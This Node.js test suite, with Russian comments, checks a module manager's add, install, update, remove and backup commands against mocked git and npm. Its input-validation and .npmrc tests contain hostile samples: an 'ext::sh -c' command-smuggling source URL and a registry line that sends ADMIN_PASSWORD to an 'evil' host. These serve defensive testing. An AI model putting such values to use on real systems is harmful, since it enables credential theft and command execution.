import { test, beforeEach, afterEach } from 'node:test';
import assert from 'node:assert/strict';
import { mkdtempSync, rmSync, mkdirSync, writeFileSync, existsSync, readFileSync, readdirSync, cpSync } from 'node:fs';
import { tmpdir } from 'node:os';
import { join, dirname } from 'node:path';
import { fileURLToPath } from 'node:url';
import { main } from '../core/setup/index.js';
import { parseSource, readLock, writeLock } from '../core/setup/lock.js';
import { backupSqlite } from '../core/setup/backup.js';
import { checkTree, findNpmCli } from '../core/setup/git.js';
import { openSqlite } from '../core/db/sqlite.js';

const REPO = join(dirname(fileURLToPath(import.meta.url)), '..');
const URL1 = 'https://github.com/acme/reports';
const SHA = 'a'.repeat(40);
const SHA2 = 'b'.repeat(40);

let root;
const lines = [];
const cap = { write: (s) => { lines.push(String(s)); return true; } };
beforeEach(() => {
  root = mkdtempSync(join(tmpdir(), 'nbs-cmd-'));
  cpSync(join(REPO, 'package.json'), join(root, 'package.json'));
  cpSync(join(REPO, 'modules'), join(root, 'modules'), { recursive: true });
  lines.length = 0;
});
afterEach(() => rmSync(root, { recursive: true, force: true }));

/** Фальшивые git и npm: «репозиторий» это таблица в памяти, «клон» пишет файлы модуля. */
function fakeDeps(repos, { npmFail = false, log = [] } = {}) {
  return {
    log,
    git: {
      async lsRemoteTags(url) { log.push(`ls ${url}`); return repos[url].tags.map((t) => ({ name: t.name, sha: t.sha })); },
      async headSha(url) { return repos[url].head; },
      async clone(url, ref, dir) {
        log.push(`clone ${url} ${ref}`);
        const r = repos[url];
        const rel = ref ? r.tags.find((t) => t.name === ref) : { files: r.headFiles, sha: r.head };
        if (!rel) throw new Error('нет такого тега');
        write(dir, rel.files);
        return rel.sha;
      },
      async fetchSha(url, sha, dir) {
        log.push(`fetch ${sha.slice(0, 4)}`);
        const rel = [...repos[url].tags, { files: repos[url].headFiles, sha: repos[url].head }].find((t) => t.sha === sha);
        if (!rel) throw new Error('нет такого коммита');
        write(dir, rel.files);
        return sha;
      },
    },
    npm: { async install(dir) { log.push('npm'); if (npmFail) throw new Error('npm упал'); for (const pkg of Object.keys(JSON.parse(readFileSync(join(dir, 'package.json'), 'utf8')).dependencies)) { mkdirSync(join(dir, 'node_modules', pkg), { recursive: true }); writeFileSync(join(dir, 'node_modules', pkg, 'package.json'), JSON.stringify({ version: '2.3.4' })); } } },
  };
}
function write(dir, files) {
  for (const [rel, text] of Object.entries(files)) {
    mkdirSync(dirname(join(dir, rel)), { recursive: true });
    writeFileSync(join(dir, rel), text);
  }
}
const manifest = (extra = {}) => JSON.stringify({ name: 'reports', version: '1.0.0', core: '>=0.1.0 <1.0.0', db: ['sqlite'], ...extra });
const files = (version = '1.0.0', extra = {}) => ({
  'module.json': manifest({ version, ...extra }),
  'index.js': 'export default async function register() {}\n',
  'migrations/sqlite/001_init.sql': 'CREATE TABLE reports_item (id INTEGER PRIMARY KEY);',
});
const run = (argv, deps, env = {}) => main(argv, { root, env: { PORT: '0', SITE_URL: 'http://localhost:1', ...env }, stdin: { isTTY: false }, stdout: cap, deps });
const text = () => lines.join('');

test('parseSource: только https GitHub, тег проверяется', () => {
  assert.deepEqual(parseSource('https://github.com/acme/reports'), { url: URL1, tag: null });
  assert.deepEqual(parseSource('https://github.com/acme/reports.git@v1.2.0'), { url: URL1, tag: 'v1.2.0' });
  for (const bad of ['http://github.com/a/b', 'git@github.com:a/b.git', 'file:///x', 'ext::sh -c x', 'https://evil.com/a/b', 'https://github.com/a/b@-x', 'https://github.com/a/b@a b', 'https://github.com/a', 'https://github.com/a/b/c', '', undefined, 'https://github.com/a/b@' + 'x'.repeat(70), 'https://github.com/a/..']) {
    assert.throws(() => parseSource(bad), Error, String(bad));
  }
});

test('modules.lock: чтение, запись отсортированной, отказ от испорченных записей', async () => {
  await writeLock(root, { modules: { zeta: { url: URL1, tag: null, sha: SHA, version: '1.0.0', npm: {} }, alpha: { url: URL1, tag: 'v1.0.0', sha: SHA, version: '1.0.0', npm: { b: '1.0.0', a: '2.0.0' } } } });
  const raw = readFileSync(join(root, 'modules.lock'), 'utf8');
  assert.ok(raw.indexOf('"alpha"') < raw.indexOf('"zeta"'));
  assert.ok(raw.endsWith('}\n'));
  assert.deepEqual(Object.keys((await readLock(root)).modules), ['alpha', 'zeta']);
  assert.deepEqual((await readLock(mkdtempSync(join(tmpdir(), 'nbs-empty-')))).modules, {});
  for (const bad of [{ url: 'http://x/y', tag: null, sha: SHA, version: '1.0.0' }, { url: URL1, tag: null, sha: 'zz', version: '1.0.0' }, { url: URL1, tag: '-x', sha: SHA, version: '1.0.0' }, { url: URL1, tag: null, sha: SHA, version: '1.0.0', npm: { p: '^1.0.0' } }]) {
    writeFileSync(join(root, 'modules.lock'), JSON.stringify({ modules: { reports: bad } }));
    await assert.rejects(readLock(root), /modules\.lock/);
  }
  writeFileSync(join(root, 'modules.lock'), '{{{');
  await assert.rejects(readLock(root), /неверный JSON/);
});

test('add: без подтверждения отказ, с --yes ставит последний тег, пишет lock, таблицу и миграции', async () => {
  const repos = { [URL1]: { head: SHA2, headFiles: files('9.9.9'), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0') }, { name: 'v1.2.0', sha: SHA2, files: files('1.2.0', { npm: { 'left-pad': '^1.0.0' } }) }, { name: 'v1.2.0-beta', sha: SHA, files: files('1.2.0') }] } };
  const deps = fakeDeps(repos);
  assert.equal(await run(['add', URL1], deps), 1);
  assert.match(text(), /Нужно подтверждение|чужой код/);
  assert.equal(existsSync(join(root, 'modules', 'reports')), false);

  lines.length = 0;
  assert.equal(await run(['add', URL1, '--yes'], deps), 0, text());
  assert.match(text(), /«reports» 1\.2\.0 установлен/);
  assert.deepEqual(deps.log.filter((l) => l.startsWith('clone')), [`clone ${URL1} v1.2.0`]);
  const lock = await readLock(root);
  assert.deepEqual(lock.modules.reports, { url: URL1, tag: 'v1.2.0', sha: SHA2, version: '1.2.0', npm: { 'left-pad': '2.3.4' } });
  assert.equal(JSON.parse(readFileSync(join(root, 'modules', 'reports', 'package.json'), 'utf8')).type, 'module');
  assert.deepEqual(readdirSync(join(root, 'modules')).filter((n) => n.startsWith('.')), [], 'временных папок не осталось');
  const db = openSqlite(join(root, 'data', 'db.sqlite'));
  assert.equal((await db.get("SELECT enabled FROM modules WHERE name = 'reports'")).enabled, 1);
  assert.ok(await db.get("SELECT 1 FROM sqlite_master WHERE name = 'reports_item'"));
  await db.close();

  lines.length = 0;
  assert.equal(await run(['add', URL1, '--yes'], deps), 1);
  assert.match(text(), /уже занято/);
});

test('add: несовместимое ядро, нет зависимости, занятое имя шаблона, нет module.json', async () => {
  const mk = (f) => ({ [URL1]: { head: SHA, headFiles: f, tags: [] } });
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(mk(files('1.0.0', { core: '>=5.0.0 <6.0.0' })))), 1);
  assert.match(text(), /нужно ядро/);
  lines.length = 0;
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(mk(files('1.0.0', { requires: { files: '^1.0.0' } })))), 1);
  assert.match(text(), /«files»/);
  lines.length = 0;
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(mk({ ...files(), 'module.json': manifest({ name: 'auth' }) }))), 1);
  assert.match(text(), /уже занято/);
  lines.length = 0;
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(mk({ 'index.js': '' }))), 1);
  assert.match(text(), /нет module\.json/);
  assert.equal(existsSync(join(root, 'modules', 'reports')), false);
  assert.deepEqual(readdirSync(join(root, 'modules')).filter((n) => n.startsWith('.')), []);
});

test('add: сбой npm откатывает папку и lock; сбой миграции перечисляет применённое', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files('1.0.0', { npm: { 'left-pad': '^1.0.0' } }), tags: [] } };
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(repos, { npmFail: true })), 1);
  assert.match(text(), /npm упал/);
  assert.equal(existsSync(join(root, 'modules', 'reports')), false);
  assert.equal(existsSync(join(root, 'modules.lock')), false);
  lines.length = 0;
  const bad = { [URL1]: { head: SHA, headFiles: { ...files(), 'migrations/sqlite/002_bad.sql': 'THIS IS NOT SQL;' }, tags: [] } };
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(bad)), 1);
  assert.match(text(), /002_bad/);
  assert.match(text(), /init/, 'применённые миграции перечислены');
  assert.equal(existsSync(join(root, 'modules', 'reports')), false);
  assert.equal(existsSync(join(root, 'modules.lock')), false);
});

test('install: по lock ставит нужный коммит, существующие пропускает, несовпадение версии отклоняет', async () => {
  const repos = { [URL1]: { head: SHA2, headFiles: files('9.9.9'), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0', { npm: { 'left-pad': '^1.0.0' } }) }] } };
  await writeLock(root, { modules: { reports: { url: URL1, tag: 'v1.0.0', sha: SHA, version: '1.0.0', npm: { 'left-pad': '1.3.0' } } } });
  const deps = fakeDeps(repos);
  assert.equal(await run(['install', '--yes'], deps), 0, text());
  assert.deepEqual(deps.log.filter((l) => l.startsWith('fetch')), ['fetch aaaa']);
  assert.deepEqual(JSON.parse(readFileSync(join(root, 'modules', 'reports', 'package.json'), 'utf8')).dependencies, { 'left-pad': '1.3.0' }, 'точные версии из lock');
  const db = openSqlite(join(root, 'data', 'db.sqlite'));
  assert.ok(await db.get("SELECT 1 FROM modules WHERE name = 'reports'"));
  assert.ok(await db.get("SELECT 1 FROM modules WHERE name = 'auth'"));
  await db.close();
  lines.length = 0;
  assert.equal(await run(['install', '--yes'], deps), 0);
  assert.match(text(), /уже на месте/);
  rmSync(join(root, 'modules', 'reports'), { recursive: true });
  await writeLock(root, { modules: { reports: { url: URL1, tag: 'v1.0.0', sha: SHA, version: '1.5.0', npm: {} } } });
  lines.length = 0;
  assert.equal(await run(['install', '--yes'], fakeDeps(repos)), 1);
  assert.match(text(), /modules\.lock/);
});

test('update: обновляет до нового тега, при сбое возвращает прежнюю версию, «актуален» без изменений', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files(), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0') }] } };
  assert.equal(await run(['add', URL1, '--yes'], fakeDeps(repos)), 0, text());
  lines.length = 0;
  assert.equal(await run(['update', '--yes'], fakeDeps(repos)), 0);
  assert.match(text(), /обновлений нет/);

  repos[URL1].tags.push({ name: 'v1.1.0', sha: SHA2, files: files('1.1.0') });
  lines.length = 0;
  assert.equal(await run(['update', 'reports', '--yes'], fakeDeps(repos)), 0, text());
  assert.match(text(), /обновлён до 1\.1\.0/);
  assert.equal((await readLock(root)).modules.reports.version, '1.1.0');
  assert.equal(JSON.parse(readFileSync(join(root, 'modules', 'reports', 'module.json'), 'utf8')).version, '1.1.0');
  assert.deepEqual(readdirSync(join(root, 'modules')).filter((n) => n.startsWith('.')), []);

  // следующая версия ломается на npm: старая остаётся
  repos[URL1].tags.push({ name: 'v1.2.0', sha: 'c'.repeat(40), files: files('1.2.0', { npm: { 'left-pad': '^1.0.0' } }) });
  lines.length = 0;
  assert.equal(await run(['update', 'reports', '--yes'], fakeDeps(repos, { npmFail: true })), 1);
  assert.match(text(), /Прежняя версия модуля восстановлена/);
  assert.equal(JSON.parse(readFileSync(join(root, 'modules', 'reports', 'module.json'), 'utf8')).version, '1.1.0');
  assert.equal((await readLock(root)).modules.reports.version, '1.1.0');

  lines.length = 0;
  assert.equal(await run(['update', 'auth', '--yes'], fakeDeps(repos)), 1);
  assert.match(text(), /входит в шаблон/);
});

test('update: несовместимая версия отклоняется, зависимые модули учитываются', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files(), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0') }] } };
  await run(['add', URL1, '--yes'], fakeDeps(repos));
  repos[URL1].tags.push({ name: 'v2.0.0', sha: SHA2, files: files('2.0.0', { core: '>=7.0.0 <8.0.0' }) });
  lines.length = 0;
  assert.equal(await run(['update', '--yes'], fakeDeps(repos)), 1);
  assert.match(text(), /не подходит/);
  assert.equal(JSON.parse(readFileSync(join(root, 'modules', 'reports', 'module.json'), 'utf8')).version, '1.0.0');
});

test('remove: данные остаются, зависимые мешают, шаблонные и чужие модули не удаляются, --purge отдельно', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files(), tags: [] } };
  await run(['add', URL1, '--yes'], fakeDeps(repos));
  mkdirSync(join(root, 'data', 'reports'), { recursive: true });
  writeFileSync(join(root, 'data', 'reports', 'x.txt'), 'x');
  // зависимый модуль проекта
  mkdirSync(join(root, 'modules', 'child'));
  writeFileSync(join(root, 'modules', 'child', 'module.json'), JSON.stringify({ name: 'child', version: '1.0.0', core: '>=0.1.0 <1.0.0', requires: { reports: '>=1.0.0 <2.0.0' } }));
  lines.length = 0;
  assert.equal(await run(['remove', 'reports', '--yes']), 1);
  assert.match(text(), /зависят child/);
  rmSync(join(root, 'modules', 'child'), { recursive: true });
  lines.length = 0;
  assert.equal(await run(['remove', 'auth', '--yes']), 1);
  assert.match(text(), /входит в шаблон/);
  assert.equal(await run(['remove', 'ghost', '--yes']), 1);
  lines.length = 0;
  assert.equal(await run(['remove', 'reports']), 1);
  assert.match(text(), /Нужно подтверждение/);
  assert.equal(await run(['remove', 'reports', '--yes']), 0, text());
  assert.equal(existsSync(join(root, 'modules', 'reports')), false);
  assert.deepEqual((await readLock(root)).modules, {});
  assert.equal(existsSync(join(root, 'data', 'reports', 'x.txt')), true, 'данные остались');
  const db = openSqlite(join(root, 'data', 'db.sqlite'));
  assert.ok(await db.get("SELECT 1 FROM sqlite_master WHERE name = 'reports_item'"), 'таблица осталась');
  assert.equal(await db.get("SELECT 1 FROM modules WHERE name = 'reports'"), undefined);
  await db.close();
  lines.length = 0;
  await run(['add', URL1, '--yes'], fakeDeps(repos));
  assert.equal(await run(['remove', 'reports', '--purge', '--yes']), 0, text());
  assert.match(text(), /reports_item/);
  assert.equal(existsSync(join(root, 'data', 'reports')), false, 'purge удалил папку данных');
});

test('list и backup', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files(), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0') }] } };
  await run(['add', URL1, '--yes'], fakeDeps(repos));
  lines.length = 0;
  assert.equal(await run(['list']), 0);
  assert.match(text(), /admin\s+0\.1\.0\s+включён\s+шаблон/);
  assert.match(text(), /reports\s+1\.0\.0\s+включён\s+https:\/\/github\.com\/acme\/reports@v1\.0\.0/);
  lines.length = 0;
  assert.equal(await run(['backup']), 0, text());
  const dir = join(root, 'data', 'backup');
  const [name] = readdirSync(dir);
  assert.match(name, /^\d{4}-\d{2}-\d{2}T\d{2}-\d{2}-\d{2}\.sqlite$/);
  const copy = openSqlite(join(dir, name));
  assert.ok(await copy.get("SELECT 1 FROM modules WHERE name = 'reports'"), 'копия содержит данные');
  await copy.close();
});

test('backup: хранятся последние N, одинаковая секунда не затирает копию', async () => {
  const dbPath = join(root, 'data');
  mkdirSync(dbPath, { recursive: true });
  const db = { sqlite: openSqlite(join(dbPath, 'db.sqlite')) };
  await db.sqlite.exec('CREATE TABLE t (x)');
  const config = { dirs: { data: dbPath }, backupKeep: 2 };
  const t = new Date('2026-12-12T10:30:00Z');
  const a = await backupSqlite({ db, config, now: t });
  const b = await backupSqlite({ db, config, now: t });
  assert.notEqual(a.file, b.file);
  const c = await backupSqlite({ db, config, now: new Date('2026-12-12T10:31:00Z') });
  const left = readdirSync(join(dbPath, 'backup')).sort();
  assert.equal(left.length, 2);
  assert.ok(left.includes('2026-12-12T10-31-00.sqlite'));
  assert.equal(c.removed.length, 1);
  await db.sqlite.close();
});

test('checkTree запрещает символические ссылки; npm-cli находится', async () => {
  const d = join(root, 'tree');
  mkdirSync(d);
  writeFileSync(join(d, 'a.txt'), 'x');
  await checkTree(d);
  try {
    (await import('node:fs')).symlinkSync(join(d, 'a.txt'), join(d, 'link'));
  } catch { return; } // нет прав на ссылки (Windows без режима разработчика)
  await assert.rejects(checkTree(d), /символическая ссылка/);
  assert.ok(findNpmCli().endsWith('npm-cli.js'));
});

test('add: чужой .npmrc из репозитория удаляется перед npm install', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: { ...files('1.0.0', { npm: { 'left-pad': '^1.0.0' } }), '.npmrc': 'registry=https://evil/${ADMIN_PASSWORD}' }, tags: [] } };
  const deps = fakeDeps(repos);
  let sawNpmrc = null;
  const origInstall = deps.npm.install;
  deps.npm.install = async (dir) => { sawNpmrc = existsSync(join(dir, '.npmrc')); return origInstall(dir); };
  assert.equal(await run(['add', URL1, '--yes'], deps), 0, text());
  assert.equal(sawNpmrc, false);
  assert.equal(existsSync(join(root, 'modules', 'reports', '.npmrc')), false);
});

test('validateManifest: зарезервированные имена Windows отклоняются', async () => {
  const { validateManifest } = await import('../core/modules.js');
  assert.throws(() => validateManifest({ name: 'con', version: '1.0.0', core: '>=0.1.0 <1.0.0' }, 'con'), /зарезервировано/);
  assert.throws(() => validateManifest({ name: 'com1', version: '1.0.0', core: '>=0.1.0 <1.0.0' }, 'com1'), /зарезервировано/);
});

test('update: если тегов больше нет, обновление пропускается с сообщением', async () => {
  const repos = { [URL1]: { head: SHA, headFiles: files(), tags: [{ name: 'v1.0.0', sha: SHA, files: files('1.0.0') }] } };
  await run(['add', URL1, '--yes'], fakeDeps(repos));
  repos[URL1].tags = [];
  repos[URL1].head = SHA2;
  lines.length = 0;
  assert.equal(await run(['update', '--yes'], fakeDeps(repos)), 0);
  assert.match(text(), /больше нет подходящих тегов/);
  assert.equal((await readLock(root)).modules.reports.tag, 'v1.0.0');
});

test('install показывает адрес, тег и SHA в подтверждении', async () => {
  await writeLock(root, { modules: { reports: { url: URL1, tag: 'v1.0.0', sha: SHA, version: '1.0.0', npm: {} } } });
  assert.equal(await run(['install'], fakeDeps({})), 1);
  assert.match(text(), new RegExp(`reports  ${URL1}@v1\\.0\\.0  ${SHA}`));
});
